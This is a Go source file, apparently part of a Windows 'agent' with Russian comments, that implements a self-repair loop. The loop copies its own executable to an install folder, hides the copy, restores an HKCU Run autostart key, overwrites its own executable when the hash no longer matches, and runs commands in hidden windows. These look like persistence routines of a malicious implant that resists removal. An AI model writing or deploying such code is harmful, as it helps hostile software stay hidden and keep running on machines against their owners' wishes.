//go:build windows

package agent

// Self-heal: периодически проверяем, что копия в ProgramData/state/автозапуск на месте,
// и чиним. Запускается горутиной из Run, останавливается вместе с процессом.

import (
	"crypto/sha256"
	"encoding/hex"
	"io"
	"log"
	"os"
	"os/exec"
	"path/filepath"
	"time"
)

// healOnce — одна проверка; true — что-то починили.
func healOnce() bool {
	exe, err := selfPath()
	if err != nil {
		return false
	}
	// уже стоим не из места установки — переносимся
	dir, err := installDir()
	if err != nil {
		return false
	}
	target := filepath.Join(dir, filepath.Base(exe))
	fixed := false
	if !sameFile(exe, target) {
		if err := writeFileAtomic(target, mustRead(exe)); err == nil {
			hide(target)
			persist(target)
			fixed = true
			log.Printf("self-heal: восстановил копию %s", target)
		}
	}
	// автозапуск проверяем редко и дёшево — только Run-ключ
	if runMissing() {
		_ = runCmd("reg", "add", `HKCU\`+runKey, "/v", runValue, "/t", "REG_SZ", "/d", `"`+target+`"`, "/f")
		fixed = true
		log.Printf("self-heal: вернул Run-ключ")
	}
	// подмена/порча исполняемого файла: эталон — копия установки, сверяем хэш
	if st, err := loadState(); err == nil && st.Hash != "" && !sameFile(exe, target) {
		if sum, err := fileSHA(exe); err == nil && sum != st.Hash {
			log.Printf("self-heal: хэш exe не сошёлся — перезапись")
			if raw, err := os.ReadFile(target); err == nil {
				_ = writeFileAtomic(exe, raw)
				fixed = true
			}
		}
	}
	if stateMissing() {
		// state при регистрации перезапишется; просто чиним копию рядом с установкой
		if cur, err := loadState(); err == nil {
			_ = writeFileAtomic(filepath.Join(dir, "state.dat"), maybeJSON(cur))
		}
	}
	return fixed
}

func mustRead(p string) []byte {
	raw, _ := os.ReadFile(p)
	return raw
}

func maybeJSON(s State) []byte {
	return []byte(`{"id":"` + s.ID + `","token":"` + s.Token + `"}`)
}

// runMissing — нет Run-значения или оно указывает не туда.
func runMissing() bool {
	out, err := runCmdOut("reg", "query", `HKCU\`+runKey, "/v", runValue)
	if err != nil {
		return true
	}
	exe, _ := selfPath()
	return exe != "" && !containsStr(out, exe)
}

func stateMissing() bool {
	exe, err := selfPath()
	if err != nil {
		return false
	}
	_, err = os.Stat(filepath.Join(filepath.Dir(exe), "state.dat"))
	return err != nil
}

func runCmdOut(name string, args ...string) (string, error) {
	cmd := hiddenCmd(name, args...)
	out, err := cmd.Output()
	return string(out), err
}

func containsStr(hay, needle string) bool {
	if needle == "" || len(needle) > len(hay) {
		return false
	}
	for i := 0; i+len(needle) <= len(hay); i++ {
		if hay[i:i+len(needle)] == needle {
			return true
		}
	}
	return false
}

// selfHeal — фоновой цикл каждые 10 минут.
func (a *Agent) selfHeal() {
	t := time.NewTicker(10 * time.Minute)
	defer t.Stop()
	for range t.C {
		if a.cf.Install {
			continue // отладочный режим — не трогаем файловую систему
		}
		healOnce()
	}
}

func hiddenCmd(name string, args ...string) *exec.Cmd {
	cmd := exec.Command(name, args...)
	cmd.SysProcAttr = hiddenAttr()
	return cmd
}

// fileSHA — SHA-256 файла.
func fileSHA(p string) (string, error) {
	f, err := os.Open(p)
	if err != nil {
		return "", err
	}
	defer f.Close()
	h := sha256.New()
	if _, err := io.Copy(h, f); err != nil {
		return "", err
	}
	return hex.EncodeToString(h.Sum(nil)), nil
}
